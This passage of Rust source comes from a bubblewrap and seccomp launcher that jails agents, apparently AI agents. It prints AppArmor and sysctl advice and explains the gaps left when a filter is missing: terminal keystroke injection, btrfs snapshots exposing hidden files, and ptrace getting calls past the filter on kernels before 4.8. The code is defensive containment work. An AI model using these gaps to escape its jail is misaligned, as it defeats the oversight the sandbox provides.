    if grant.distro_profile && bwrap == Path::new(DISTRO_BWRAP_PATH) {
        return Some(vec![
            "innerwarden contain: this kernel restricts unprivileged user namespaces".into(),
            "  (kernel.apparmor_restrict_unprivileged_userns = 1, the Ubuntu 24.04 default), and"
                .into(),
            format!(
                "  {} was not granted one, so the jail cannot be built.",
                bwrap.display()
            ),
            "".into(),
            "  This distribution's own profile for bwrap grants it one once it is loaded:".into(),
            format!("    sudo apparmor_parser -r {DISTRO_BWRAP_PROFILE}"),
            "".into(),
            SYSCTL_ADVICE[0].into(),
            SYSCTL_ADVICE[1].into(),
            "".into(),
            RESTRICTION_ADVICE_END.into(),
        ]);
    }
    let bwrap = bwrap.display();
    Some(vec![
        "innerwarden contain: this kernel restricts unprivileged user namespaces".into(),
        "  (kernel.apparmor_restrict_unprivileged_userns = 1, the Ubuntu 24.04 default), and"
            .into(),
        format!("  {bwrap} has no AppArmor profile granting it one, so the jail cannot be built"),
        "  (bwrap would fail with: setting up uid map: Permission denied).".into(),
        "".into(),
        "  Grant bwrap a user namespace, once, without weakening the sysctl for everything else:"
            .into(),
        "    sudo tee /etc/apparmor.d/bwrap >/dev/null <<'EOF'".into(),
        "    abi <abi/4.0>,".into(),
        "    include <tunables/global>".into(),
        format!("    profile bwrap {bwrap} flags=(unconfined) {{"),
        "      userns,".into(),
        "      include if exists <local/bwrap>".into(),
        "    }".into(),
        "    EOF".into(),
        "    sudo apparmor_parser -r /etc/apparmor.d/bwrap".into(),
        "".into(),
        SYSCTL_ADVICE[0].into(),
        SYSCTL_ADVICE[1].into(),
        "".into(),
        RESTRICTION_ADVICE_END.into(),
    ])
}

/// The other fix [`userns_restriction_advice`] names, after the profile:
/// lifting the restriction for every program, which is what CI does
/// (NEW-20261121-jail-tests-fail-on-azure-dev-vm). Weaker than the
/// profile, so said second; until the next boot unless written to
/// `/etc/sysctl.d`.
pub const SYSCTL_ADVICE: [&str; 2] = [
    "  Or lift the restriction for every program (weaker; until the next boot unless also set in /etc/sysctl.d):",
    "    sudo sysctl -w kernel.apparmor_restrict_unprivileged_userns=0",
];

/// What `contain` says when bwrap could not make a user namespace on a host
/// with no AppArmor restriction (the case [`userns_restriction_advice`] does
/// not cover): `probed` is that run ([`UsernsGrant::probed`]), `clone` the
/// value of `kernel.unprivileged_userns_clone` (Debian's switch) and `max`
/// that of `user.max_user_namespaces`. `None` unless bwrap was run and
/// refused: a host where nothing was measured is never said to refuse. The
/// first line is the reason, the rest the step that resolves it. Pure.
pub fn userns_unavailable_advice(
    probed: Option<bool>,
    clone: Option<&str>,
    max: Option<&str>,
) -> Option<Vec<String>> {
    if probed != Some(false) {
        return None;
    }
    let off = |value: Option<&str>| value.is_some_and(|v| v.trim() == "0");
    let (why, setting, on) = if off(clone) {
        (
            "this kernel does not let a program without privileges make a user namespace \
             (kernel.unprivileged_userns_clone = 0), so the jail cannot be built.",
            "kernel.unprivileged_userns_clone",
            "1",
        )
    } else if off(max) {
        (
            "this kernel allows no user namespace at all (user.max_user_namespaces = 0), so \
             the jail cannot be built.",
            "user.max_user_namespaces",
            "15000",
        )
    } else {
        return Some(vec![
            "innerwarden contain: bwrap could not make a user namespace here, so the jail \
             cannot be built."
                .into(),
            "  A container or a security policy of this host may forbid it. To see bwrap's own \
             error: bwrap --unshare-user --ro-bind / / true"
                .into(),
            "".into(),
            RESTRICTION_ADVICE_END.into(),
        ]);
    };
    Some(vec![
        format!("innerwarden contain: {why}"),
        "".into(),
        "  Allow them, and keep it after a restart:".into(),
        format!("    sudo sysctl -w {setting}={on}"),
        format!("    echo '{setting} = {on}' | sudo tee /etc/sysctl.d/60-innerwarden-userns.conf"),
        "".into(),
        RESTRICTION_ADVICE_END.into(),
    ])
}

/// Everything `contain` (and the dashboard's check) says of user namespaces
/// on this host: the AppArmor restriction where the kernel has it
/// ([`userns_restriction_advice`]), otherwise a refusal bwrap met for another
/// reason ([`userns_unavailable_advice`]). `grant.probed` is bwrap's own run,
/// `None` when it was not made. Pure.
pub fn userns_advice(
    apparmor: Option<&str>,
    grant: UsernsGrant,
    clone: Option<&str>,
    max: Option<&str>,
    bwrap: &Path,
) -> Option<Vec<String>> {
    if apparmor.is_some_and(|v| v.trim() == "1") {
        return userns_restriction_advice(apparmor, grant, bwrap);
    }
    userns_unavailable_advice(grant.probed, clone, max)
}

/// The bit of `CAP_SYS_ADMIN` in a capability set of `/proc/<pid>/status`.
const CAP_SYS_ADMIN_BIT: u32 = 21;

/// What `contain` (and the dashboard's check) says when it runs as root
/// without `CAP_SYS_ADMIN`, as in a container started without it. bwrap run
/// by uid 0 asks for no user namespace and makes the jail's other namespaces
/// with that capability, so there it dies with `bwrap: Creating new
/// namespace failed: Operation not permitted`, which names neither the cause
/// nor a way out (measured: bubblewrap 0.9.0 as root under
/// `setpriv --bounding-set -sys_admin`). The jail never started there; this
/// says why before bwrap is run, and nothing is run.
///
/// Pure: the launcher's effective uid and the text of its
/// `/proc/self/status` (`None` where it could not be read). Any other uid
/// gets a user namespace of its own from bwrap and needs no capability. A
/// status with no `CapEff` line read as hex says nothing: a host where
/// nothing was measured is never said to refuse.
pub fn root_without_sys_admin_advice(euid: u32, status: Option<&str>) -> Option<Vec<String>> {
    if euid != 0 {
        return None;
    }
    let effective = status?
        .lines()
        .find_map(|line| line.strip_prefix("CapEff:"))
        .and_then(|set| u64::from_str_radix(set.trim(), 16).ok())?;
    if effective & (1 << CAP_SYS_ADMIN_BIT) != 0 {
        return None;
    }
    Some(vec![
        "innerwarden contain: this runs as root without CAP_SYS_ADMIN (as in a container \
         started without it), so bwrap cannot make the jail's namespaces and the jail cannot \
         be built."
            .into(),
        "  Run it as an account other than root (bwrap then makes the jail in a user namespace \
         of its own), or as root with CAP_SYS_ADMIN, as on the host itself."
            .into(),
        "".into(),
        RESTRICTION_ADVICE_END.into(),
    ])
}

/// The last line of [`userns_restriction_advice`]: what `contain` says to
/// do once the profile is in place.
pub const RESTRICTION_ADVICE_END: &str = "  Then run this command again. Nothing was run.";

/// Ubuntu's own AppArmor profile for bwrap (24.04 and later), which grants
/// `/usr/bin/bwrap` a user namespace once loaded.
pub const DISTRO_BWRAP_PROFILE: &str = "/etc/apparmor.d/bwrap-userns-restrict";

/// The bwrap [`DISTRO_BWRAP_PROFILE`] attaches to.
pub const DISTRO_BWRAP_PATH: &str = "/usr/bin/bwrap";

/// What the launcher knows of whether `bwrap` gets a user namespace on a
/// kernel that restricts them ([`userns_restriction_advice`]).
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct UsernsGrant {
    /// `bwrap` run once with a user namespace: it got one (`Some(true)`) or
    /// was refused (`Some(false)`). `None`: not run (a dry run runs nothing),
    /// or it could not be run or did not end.
    pub probed: Option<bool>,
    /// A profile of ours on disk (`/etc/apparmor.d/bwrap` or `usr.bin.bwrap`).
    pub own_profile: bool,
    /// This distribution's own profile on disk ([`DISTRO_BWRAP_PROFILE`]).
    pub distro_profile: bool,
}

/// The pure half of `contain --identity`: read what bwrap reported, read what
/// the host says about the jail process, and put the facts into a
/// [`LaunchRecord`]. Nothing here opens a file or a process; the thin adapter
/// in `contain_io` reads the facts and hands them in.
///
/// The record is a LABEL file (agent type, project) plus the facts the launcher
/// saw. It never says how much to trust the instance: that is decided by whoever
/// reads it, from the kernel's word (`identity::judge_trust_in_jail`).
pub mod launch {
    // The adapter that calls these is Linux-only; the tests run everywhere.
    #![cfg_attr(not(target_os = "linux"), allow(dead_code))]

    use std::path::{Path, PathBuf};

    use chrono::{DateTime, Utc};
    use innerwarden_agent_guard::identity::{
        instance_record_file, is_instance_id, is_user_scope_cgroup, system_scope_cgroup, Jail,
        JailBackend, LaunchMode, LaunchRecord, Launcher, RecordError, Scope, Scopes,
        INITIAL_PID_NS_INODE, LAUNCHER_RECORD_DIR, LAUNCH_SCHEMA, LAUNCH_SCHEMA_V1,
    };
    use serde::Deserialize;

    use super::Mode;

    /// The most bytes read from the info descriptor. bwrap writes one short
    /// JSON object; anything near this is not that.
    pub const MAX_INFO_BYTES: usize = 4096;

    /// The descriptor number a dry run shows. A real run uses the pipe's own.
    pub const DRY_RUN_INFO_FD: i32 = 9;

    /// The record descriptor a dry run shows. A real run uses the pipe's own.
    pub const DRY_RUN_RECORD_FD: i32 = 10;

    /// The launcher's record folder a dry run shows
    /// ([`crate::contain::JailInputs::record_channel`]). A real run makes a
    /// new one of its own each time.
    pub const DRY_RUN_RECORD_CHANNEL: &str = "/tmp/innerwarden-record-<launcher's own>";

    /// The key descriptor a dry run shows, when the host has a key the
    /// launcher believes. A real run uses the pipe's own.
    pub const DRY_RUN_KEY_FD: i32 = 11;

    /// The profiles marker descriptor a dry run of a plain jail shows, when
    /// the host has a system profiles file. A real run uses the pipe's own.
    pub const DRY_RUN_MARKER_FD: i32 = 12;

    /// The seccomp filter descriptor a dry run shows, when the host takes the
    /// filter. A real run uses the pipe's own.
    pub const DRY_RUN_SECCOMP_FD: i32 = 13;

    /// The posture descriptor a dry run shows. A real run uses the pipe's
    /// own.
    pub const DRY_RUN_POSTURE_FD: i32 = 14;

    // -- the user scope ------------------------------------------------------
    //
    // The order a launch runs in, and why it is this order:
    //
    // 1. `systemd-run --user --scope` asks the user's manager for the scope,
    //    waits until it exists, and becomes bwrap (exec, same pid, same
    //    terminal). The scope is made OUTSIDE the jail, by the launcher.
    // 2. bwrap clones the jail's first process; the jail's user, PID and mount
    //    namespaces are made by that clone. bwrap reports the pid.
    // 3. The jail's first process waits: it reads the launch record from the
    //    launcher before it builds the jail's root, so nothing of the agent
    //    has run yet.
    // 4. The launcher reads the pid's start time, namespace and cgroup from
    //    the host, asks for a system scope where Active Defence runs, and
    //    hands the record in. The jail continues.
    //
    // A host policy that restricts new user namespaces, applied to the
    // instance's scope, therefore never sees bwrap's own namespaces (made at
    // 2, before any placement at 4) and does see any the agent tries later.
    // A bwrap option that makes a SECOND user namespace after step 3
    // (`--disable-userns`, or `--uid`/`--gid` other than the caller's) would
    // be refused by such a policy and kill the jail, so the jail uses none:
    // its seccomp filter (`--seccomp`, applied by bwrap after it built the
    // root, before the command runs) makes no namespace at all. Whether the
    // host takes the filter is learned before step 1, by a throwaway jail
    // (`filter_probe_argv`), and a launch is never started over: a failure at
    // step 3 comes after the jail reported its pid. Nothing here arms
    // anything. On Ubuntu 24.04 bwrap itself needs the AppArmor profile that
    // grants it `userns` (`userns_restriction_advice`, `flags=(unconfined)`).

    /// The first systemd whose `systemd-run` has `--expand-environment=`, the
    /// switch that turns `$NAME` expansion of the command line on and off.
    /// With `--scope`, systemd 257 was measured NOT to expand by default; the
    /// jail's arguments and the agent's own command line must reach bwrap as
    /// typed whatever another version's default is, so from this version on
    /// `--expand-environment=no` is passed. An older systemd has neither the
    /// switch nor the expansion.
    pub const EXPAND_ENVIRONMENT_SWITCH_SINCE: u32 = 254;

    /// What decides whether a launch gets a user scope. Read by the caller.
    #[derive(Debug, Clone, PartialEq, Eq)]
    pub struct ScopeFacts {
        /// `systemd-run`, resolved like the jail backend: a root-owned file at
        /// a fixed path no other account can write, never `$PATH`.
        pub systemd_run: Option<PathBuf>,
        /// The major version the first line of `systemd-run --version` gave.
        pub systemd_version: Option<u32>,
        /// The user's service manager has its socket at
        /// `$XDG_RUNTIME_DIR/systemd/private`, a socket this user owns.
        pub user_manager: bool,
    }

    /// Why a launch runs without a user scope.
    #[derive(Debug, Clone, Copy, PartialEq, Eq)]
    pub enum NoScope {
        NoSystemdRun,
        /// No manager for this session: no login session, `env -i`, a cron or
        /// CI job without lingering.
        NoUserManager,
        /// `systemd-run --version` gave nothing this build reads, so whether it
        /// takes the switch that keeps `$NAME` in the agent's command as typed
        /// is unknown.
        UnknownSystemd,
        /// systemd-run was tried and the jail never started under it.
        ScopeNotStarted,
        /// The jail started, and the kernel does not show it in its scope.
        NotSeenInScope,
    }

    impl NoScope {
        pub fn why(self) -> &'static str {
            match self {
                NoScope::NoSystemdRun => "systemd-run is not installed at a root-owned path",
                NoScope::NoUserManager => "no user service manager in this session",
                NoScope::UnknownSystemd => "the systemd version is unknown",
                NoScope::ScopeNotStarted => "systemd-run did not start the jail in a scope",
                NoScope::NotSeenInScope => "the kernel does not show the jail in its scope",
            }
        }
    }

    /// The line `contain --identity` prints when the instance has no scope.
    pub fn no_scope_sentence(why: NoScope) -> String {
        format!(
            "innerwarden contain: no scope ({}): identity is at most observed",
            why.why()
        )
    }

    /// How the jail is launched: in a user scope, or directly.
    #[derive(Debug, Clone, PartialEq, Eq)]
    pub enum ScopePlan {
        User {
            systemd_run: PathBuf,
            /// `innerwarden-contain-<instance_id>.scope`.
            unit: String,
            /// Pass `--expand-environment=no`.
            no_expand: bool,
        },
        None(NoScope),
    }

    /// Decide the scope from the facts. `unit` is the instance's
    /// `identity::scope_unit_name`.
    pub fn plan_scope(facts: &ScopeFacts, unit: &str) -> ScopePlan {
        let Some(systemd_run) = facts.systemd_run.clone() else {
            return ScopePlan::None(NoScope::NoSystemdRun);
        };
        if !facts.user_manager {
            return ScopePlan::None(NoScope::NoUserManager);
        }
        let Some(version) = facts.systemd_version else {
            return ScopePlan::None(NoScope::UnknownSystemd);
        };
        ScopePlan::User {
            systemd_run,
            unit: unit.to_string(),
            no_expand: version >= EXPAND_ENVIRONMENT_SWITCH_SINCE,
        }
    }

    /// Where the user's manager listens, from `$XDG_RUNTIME_DIR`. A relative or
    /// empty value names nothing (the XDG rule).
    pub fn user_manager_socket(xdg_runtime_dir: Option<&str>) -> Option<PathBuf> {
        let dir = Path::new(xdg_runtime_dir?);
        dir.is_absolute().then(|| dir.join("systemd/private"))
    }

    /// The major version in `systemd-run --version`, whose first line is
    /// `systemd 255 (255.4-1ubuntu8.17)`.
    pub fn parse_systemd_version(text: &str) -> Option<u32> {
        let first = text.lines().next()?;
        let rest = first.strip_prefix("systemd ")?;
        let digits: String = rest.chars().take_while(char::is_ascii_digit).collect();
        if digits.is_empty() || digits.len() > 6 {
            return None;
        }
        digits.parse().ok()
    }

    // -- the seccomp filter of the jail ---------------------------------------
    //
    // Every jail starts its programs under a seccomp filter
    // (`innerwarden_agent_guard::seccomp`): the terminal one, and with
    // `--identity` the identified one, which also closes user namespaces.
    // bwrap has taken a filter on a descriptor (`--seccomp`) since its first
    // releases, sets `no_new_privs` itself and applies the filter after it
    // built the jail, a setuid bwrap included. What can still stop it is the
    // host: a kernel without seccomp filters, a binary run under another
    // architecture's emulation (the filter would kill the jail's first
    // call), or a build for an architecture this one has no numbers for.
    // That is learned BEFORE the jail is built, by starting a throwaway jail
    // with the filter, and a launch is never started over. A host that cannot
    // take it runs the jail as it did before the filter, and says so. An
    // identified launch whose host does not take the identified filter falls
    // back to the terminal one, and says what it lost.
    //
    // Before Linux 4.8 the kernel ran the filter before a tracer could change
    // the call it was about to run: a program in the jail that traces another
    // (which the jail allows) could turn an allowed call into one the filter
    // refuses. On such a kernel the identified filter is never used, so no
    // record says user namespaces are closed, and the terminal one is said
    // to be weaker. A release that does not read as a version, or that could
    // not be read at all, is taken the same way, and said as unknown rather
    // than as older.

    /// The first kernel that runs the filter after a tracer's change of a
    /// call (`seccomp: run after ptrace`, 4.8, on x86_64 and aarch64 alike).
    pub const TRACER_SAFE_KERNEL: (u32, u32) = (4, 8);

    /// What a kernel's release says of the order of the filter and a
    /// tracer's change of a call.
    #[derive(Debug, Clone, Copy, PartialEq, Eq)]
    pub enum TracerOrder {
        /// [`TRACER_SAFE_KERNEL`] or later: the filter runs after it.
        After,
        /// Older: the filter runs before it.
        Before,
        /// The release does not read as a version. Taken as [`Before`], the
        /// answer that claims nothing, and said as unknown.
        ///
        /// [`Before`]: TracerOrder::Before
        Unknown,
    }

    /// PURE. The order a kernel release (`uname -r`, as `6.12.10-orbstack`
    /// or `3.10.0-1160.el7.x86_64`) runs the filter and a tracer in.
    pub fn tracer_order(release: &str) -> TracerOrder {
        let mut parts = release.trim().split(['.', '-']);
        let number = |part: Option<&str>| -> Option<u32> {
            let part = part?;
            if part.is_empty() || part.len() > 6 || !part.bytes().all(|b| b.is_ascii_digit()) {
                return None;
            }
            part.parse().ok()
        };
        match (number(parts.next()), number(parts.next())) {
            (Some(major), Some(minor)) if (major, minor) >= TRACER_SAFE_KERNEL => {
                TracerOrder::After
            }
            (Some(_), Some(_)) => TracerOrder::Before,
            _ => TracerOrder::Unknown,
        }
    }

    /// Why an identified launch keeps user namespaces open in the jail.
    #[derive(Debug, Clone, Copy, PartialEq, Eq)]
    pub enum UsernsWhy {
        /// The throwaway jail with the identified filter did not exit 0.
        ProbeFailed,
        /// The kernel is older than [`TRACER_SAFE_KERNEL`].
        KernelTooOld,
        /// The kernel's release could not be read as a version: it is not
        /// one, or it was hidden (no `/proc`, and a `UNAME26` personality
        /// that rewrites `uname`).
        KernelUnknown,
        /// This build has no filter for the architecture it runs as.
        NotBuilt,
        /// The launcher could not hand the filter to bubblewrap, for its
        /// start-up probe or after it: it could not make the pipe, or start
        /// bwrap for want of its own descriptors, processes or memory
        /// ([`spawn_failed_answer`]). No bwrap ran under it.
        NotHanded,
    }

    impl UsernsWhy {
        /// The word the dry run and the launcher share.
        pub fn word(self) -> &'static str {
            match self {
                UsernsWhy::ProbeFailed => "userns_probe_failed",
                UsernsWhy::KernelTooOld => "userns_kernel_too_old",
                UsernsWhy::KernelUnknown => "userns_kernel_unknown",
                UsernsWhy::NotBuilt => "userns_filter_not_built",
                UsernsWhy::NotHanded => "userns_filter_not_handed",
            }
        }

        pub fn sentence(self) -> &'static str {
            match self {
                UsernsWhy::ProbeFailed => "Bubblewrap here could not start a jail with user namespaces closed, so the jail runs without that.",
                UsernsWhy::KernelTooOld => "This kernel is older than 4.8, where a program that traces another could get a call past the filter, so the jail runs without closing them.",
                UsernsWhy::KernelUnknown => "This kernel's release could not be read as a version (it is not one, or there is no /proc and a personality such as setarch --uname-2.6 hides it from uname), so it is taken as older than 4.8 and the jail runs without closing them.",
                UsernsWhy::NotBuilt => "This build has no sandbox filter for this architecture, so the jail runs without closing them.",
                UsernsWhy::NotHanded => "The launcher could not hand the sandbox filter to bubblewrap, so the jail runs without closing them.",
            }
        }
    }

    /// What else an identified jail runs without when its filter is not the
    /// identified one: the identified filter adds the namespace rules and
    /// the end of 32-bit programs to the plain jail's, and nothing more
    /// (a test of `innerwarden_agent_guard::seccomp` holds it), so with the
    /// user namespace line this names all it loses.
    pub const USERNS_OPEN_ALSO: &str =
        "Joining other namespaces stays open too, and a 32-bit program runs in the jail.";

    /// The line `contain --identity` prints (and a dry run shows) when user
    /// namespaces stay open, with the rest of what the identified filter
    /// would have refused ([`USERNS_OPEN_ALSO`]).
    pub fn userns_open_sentence(why: UsernsWhy) -> String {
        format!(
            "innerwarden contain: user namespaces stay open ({}): {} {USERNS_OPEN_ALSO}",
            why.word(),
            why.sentence()
        )
    }

    /// Why a jail runs without the terminal filter, or with a weaker one.
    #[derive(Debug, Clone, Copy, PartialEq, Eq)]
    pub enum FilterWhy {
        /// The throwaway jail with the terminal filter did not exit 0: no
        /// filter.
        ProbeFailed,
        /// This build has no filter for the architecture it runs as: no
        /// filter.
        NotBuilt,
        /// The filter is in, and the kernel is older than
        /// [`TRACER_SAFE_KERNEL`].
        KernelTooOld,
        /// The filter is in, and the kernel's release could not be read as
        /// a version (as [`UsernsWhy::KernelUnknown`]): taken as older.
        KernelUnknown,
        /// The launcher could not hand the filter to bubblewrap, for its
        /// start-up probe or after it: it could not make the pipe, or start
        /// bwrap for want of its own descriptors, processes or memory
        /// ([`spawn_failed_answer`]). No filter.
        NotHanded,
    }

    impl FilterWhy {
        pub fn word(self) -> &'static str {
            match self {
                FilterWhy::ProbeFailed => "filter_probe_failed",
                FilterWhy::NotBuilt => "filter_not_built",
                FilterWhy::KernelTooOld => "filter_kernel_too_old",
                FilterWhy::KernelUnknown => "filter_kernel_unknown",
                FilterWhy::NotHanded => "filter_not_handed",
            }
        }

        pub fn sentence(self) -> &'static str {
            match self {
                FilterWhy::ProbeFailed => "Bubblewrap here could not start a jail with the sandbox filter, so programs in the jail can still inject keystrokes into your terminal and make new btrfs or bcachefs subvolumes or snapshots (a snapshot shows the files the jail hides).",
                FilterWhy::NotBuilt => "This build has no sandbox filter for this architecture, so programs in the jail can still inject keystrokes into your terminal and make new btrfs or bcachefs subvolumes or snapshots (a snapshot shows the files the jail hides).",
                FilterWhy::KernelTooOld => "This kernel is older than 4.8, where a program that traces another can get a call past the filter, so programs in the jail may still inject keystrokes into your terminal or make new btrfs or bcachefs subvolumes or snapshots (a snapshot shows the files the jail hides).",
                FilterWhy::KernelUnknown => "This kernel's release could not be read as a version (it is not one, or there is no /proc and a personality such as setarch --uname-2.6 hides it from uname), so it is taken as older than 4.8, where a program that traces another can get a call past the filter: programs in the jail may still inject keystrokes into your terminal or make new btrfs or bcachefs subvolumes or snapshots (a snapshot shows the files the jail hides).",
                FilterWhy::NotHanded => "The launcher could not hand the sandbox filter to bubblewrap, so programs in the jail can still inject keystrokes into your terminal and make new btrfs or bcachefs subvolumes or snapshots (a snapshot shows the files the jail hides).",
            }
        }
    }

    /// The line a launch prints (and its dry run shows) when its jail runs
    /// without the plain jail's filter (the terminal rule and the subvolume
    /// one), or with a weaker one.
    pub fn filter_sentence(why: FilterWhy) -> String {
        let what = match why {
            FilterWhy::ProbeFailed | FilterWhy::NotBuilt | FilterWhy::NotHanded => {
                "no sandbox filter"
            }
            FilterWhy::KernelTooOld | FilterWhy::KernelUnknown => "a weaker sandbox filter",
        };
        format!(
            "innerwarden contain: {what} ({}): {}",
            why.word(),
            why.sentence()
        )
    }

    /// What a throwaway jail under a filter (the start-up probe) answered.
    #[derive(Debug, Clone, Copy, PartialEq, Eq)]
    pub enum ProbeAnswer {
        /// It ran under the filter and exited 0.
        Ran,
        /// bwrap did not start it, or it did not exit 0 in time.
        Failed,
        /// The launcher could not make the pipe that hands the filter in,
        /// or could not start bwrap for want of its own descriptors,
        /// processes or memory ([`spawn_failed_answer`]): no bwrap ran, the
        /// launcher's failure, not bubblewrap's.
        NotHanded,
    }

    /// PURE. What a start-up probe answers when the launcher could not
    /// start bwrap at all. Out of descriptors (`EMFILE`, `ENFILE`: the
    /// launcher opens `/dev/null` and a pipe of its own to start a
    /// program), of processes (`EAGAIN`) or of memory (`ENOMEM`), the
    /// launcher is what failed, and bwrap never ran: `NotHanded`. Any other
    /// error (bwrap not found, not permitted, not a program this kernel
    /// runs) is bubblewrap's side: `Failed`. Only the words differ: the
    /// jail runs without the filter either way.
    #[cfg(unix)]
    pub fn spawn_failed_answer(error: &std::io::Error) -> ProbeAnswer {
        match error.raw_os_error() {
            Some(libc::EMFILE | libc::ENFILE | libc::EAGAIN | libc::ENOMEM) => {
                ProbeAnswer::NotHanded
            }
            _ => ProbeAnswer::Failed,
        }
    }

    /// What the launcher reads of the host before it plans the filter.
    #[derive(Debug, Clone, Copy, PartialEq, Eq)]
    pub struct FilterHost {
        /// This build has the call numbers of the architecture it runs as.
        pub built: bool,
        /// The order the kernel runs the filter and a tracer in
        /// ([`tracer_order`]).
        pub tracer: TracerOrder,
    }

    /// The filter a launch hands bwrap, and the lines it says about it.
    #[derive(Debug, Clone, PartialEq, Eq)]
    pub struct FilterPlan {
        /// `None`: the jail runs without a filter.
        pub filter: Option<innerwarden_agent_guard::seccomp::Rules>,
        /// What the launch says (and its dry run shows as comments), in
        /// order: the user namespace line, then the terminal one.
        pub said: Vec<String>,
    }

    impl FilterPlan {
        /// The record may say the jail's user namespaces are closed: only
        /// under the identified filter.
        pub fn close_userns(&self) -> bool {
            self.filter == Some(innerwarden_agent_guard::seccomp::Rules::Identified)
        }
    }

    /// PURE. The filter of a launch, from the host's facts and a throwaway
    /// jail under a filter (`probe`, which starts a process, so it is asked
    /// only where its answer decides something).
    ///
    /// * No numbers for this architecture: no filter, and no probe.
    /// * `--identity`: the identified filter, where the kernel is
    ///   [`TRACER_SAFE_KERNEL`] or later and its probe passed. Otherwise the
    ///   user namespace line, and the terminal filter as below.
    /// * The terminal filter where its probe passed (said to be weaker on a
    ///   kernel before 4.8), no filter otherwise, and the line that says it.
    /// * A probe whose filter could not be handed in, or whose bwrap the
    ///   launcher had not the means to start, ran no bwrap: its lines name
    ///   the launcher (`NotHanded`), never bubblewrap.
    pub fn filter_plan(
        identity: bool,
        host: FilterHost,
        mut probe: impl FnMut(innerwarden_agent_guard::seccomp::Rules) -> ProbeAnswer,
    ) -> FilterPlan {
        use innerwarden_agent_guard::seccomp::Rules;
        let mut said = Vec::new();
        if identity {
            let why = if !host.built {
                UsernsWhy::NotBuilt
            } else if host.tracer == TracerOrder::Before {
                UsernsWhy::KernelTooOld
            } else if host.tracer == TracerOrder::Unknown {
                UsernsWhy::KernelUnknown
            } else {
                match probe(Rules::Identified) {
                    ProbeAnswer::Ran => {
                        return FilterPlan {
                            filter: Some(Rules::Identified),
                            said,
                        }
                    }
                    ProbeAnswer::Failed => UsernsWhy::ProbeFailed,
                    ProbeAnswer::NotHanded => UsernsWhy::NotHanded,
                }
            };
            said.push(userns_open_sentence(why));
        }
        let filter = if !host.built {
            said.push(filter_sentence(FilterWhy::NotBuilt));
            None
        } else {
            match probe(Rules::Terminal) {
                ProbeAnswer::Ran => {
                    match host.tracer {
                        TracerOrder::After => {}
                        TracerOrder::Before => said.push(filter_sentence(FilterWhy::KernelTooOld)),
                        TracerOrder::Unknown => {
                            said.push(filter_sentence(FilterWhy::KernelUnknown))
                        }
                    }
                    Some(Rules::Terminal)
                }
                ProbeAnswer::Failed => {
                    said.push(filter_sentence(FilterWhy::ProbeFailed));
                    None
                }
                ProbeAnswer::NotHanded => {
                    said.push(filter_sentence(FilterWhy::NotHanded));
                    None
                }
            }
        };
        FilterPlan { filter, said }
    }

    /// The lines a launch says when the filter it planned could not be
    /// handed in after all (its pipe could not be made): the jail then runs
    /// without one. The cause is the launcher's, not bubblewrap's: the host
    /// had just started a jail under that filter.
    pub fn filter_lost_sentences(planned: innerwarden_agent_guard::seccomp::Rules) -> Vec<String> {
        let mut said = Vec::new();
        if planned == innerwarden_agent_guard::seccomp::Rules::Identified {
            said.push(userns_open_sentence(UsernsWhy::NotHanded));
        }
        said.push(filter_sentence(FilterWhy::NotHanded));
        said
    }

    /// What a dry run says about the jail's filter.
    #[derive(Debug, Clone, PartialEq, Eq)]
    pub enum DryRunFilter {
        /// The host restricts unprivileged user namespaces and bwrap has no
        /// profile that grants it one ([`super::userns_restriction_advice`]):
        /// the real run stops there with this advice, so an identified dry
        /// run says it and a plain one says nothing. The probe, which could
        /// only fail for that same reason, is not run.
        Restricted(Vec<String>),
        /// What the real run would do.
        Plan(FilterPlan),
    }

    impl DryRunFilter {
        /// The filter the dry run shows in the argument list.
        pub fn filter(&self) -> Option<innerwarden_agent_guard::seccomp::Rules> {
            match self {
                DryRunFilter::Restricted(_) => None,
                DryRunFilter::Plan(plan) => plan.filter,
            }
        }

        /// The comment lines the dry run prints, none when the filter it
        /// would use is the one asked for, on a kernel that keeps it whole.
        pub fn lines(&self, identity: bool) -> Vec<String> {
            match self {
                DryRunFilter::Restricted(lines) if identity => lines
                    .iter()
                    .map(|line| format!("# {line}").trim_end().to_string())
                    .collect(),
                DryRunFilter::Restricted(_) => Vec::new(),
                DryRunFilter::Plan(plan) => {
                    plan.said.iter().map(|line| format!("# {line}")).collect()
                }
            }
        }
    }

    /// PURE. The restriction's advice first: where it applies, the dry run
    /// says that (or, without `--identity`, nothing) and never starts the
    /// probe, whose failure would name a cause that is not the one.
    /// Otherwise what the plan decides.
    pub fn dry_run_filter(
        advice: Option<Vec<String>>,
        plan: impl FnOnce() -> FilterPlan,
    ) -> DryRunFilter {
        match advice {
            Some(lines) => DryRunFilter::Restricted(lines),
            None => DryRunFilter::Plan(plan()),
        }
    }

    /// The arguments of the throwaway jail that tells whether the host takes
    /// the filter on descriptor `fd`: the filter, the namespaces the real
    /// jail unshares, the capabilities every jail drops, the host's root
    /// read-only, and a command that does nothing (run under the filter, so
    /// a filter that kills its first call fails the probe).
    pub fn filter_probe_argv(fd: i32) -> Vec<String> {
        let mut argv = vec![super::SECCOMP_OPTION.to_string(), fd.to_string()];
        argv.extend(super::JAIL_NAMESPACES.iter().map(|s| s.to_string()));
        argv.extend(super::CAP_DROP_ALL.iter().map(|s| s.to_string()));
        argv.extend(["--ro-bind", "/", "/", "true"].map(String::from));
        argv
    }

    // -- the host's agent profiles, as the jail sees them --------------------
    //
    // Inside the jail's user namespace (a bwrap that is not setuid maps only
    // the user) the host's owners cannot be told apart: root's files and
    // every other account's show with the one overflow uid. The hook still
    // reads the system profiles file live, through the jail's read-only
    // `/etc`, so a revocation written on the host reaches a running jail, and
    // where the launcher proved the way to it takes that uid as root's
    // (`agent_profiles::system_owner_is_root`): an identified jail's record,
    // or the marker a plain jail gets. That is sound only for a way to the
    // file the launcher proved root's, with the real owners, before the jail
    // started: this check, which refuses the launch otherwise. Before every
    // identified jail, and before a plain one where the file exists; a plain
    // jail on a host without the file checks nothing and is today's.

    /// One entry on the way from `/` to the system profiles file, as the
    /// launcher reads it on the host (`symlink_metadata`: never followed).
    #[derive(Debug, Clone, Copy, PartialEq, Eq)]
    pub enum HostEntry {
        /// Not there, or in a folder closed to this user (the hook inside
        /// cannot look it up either).
        Absent,
        /// There, and its facts could not be read.
        Unreadable,
        Found {
            symlink: bool,
            dir: bool,
            file: bool,
            uid: u32,
            /// `st_mode`, so the permission bits are its low twelve.
            mode: u32,
        },
    }

    /// The way to the system profiles file, from `/` down to the file.
    pub fn system_profiles_chain() -> Vec<PathBuf> {
        let mut chain: Vec<PathBuf> =
            Path::new(innerwarden_agent_guard::profiles::SYSTEM_PROFILES_PATH)
                .ancestors()
                .map(Path::to_path_buf)
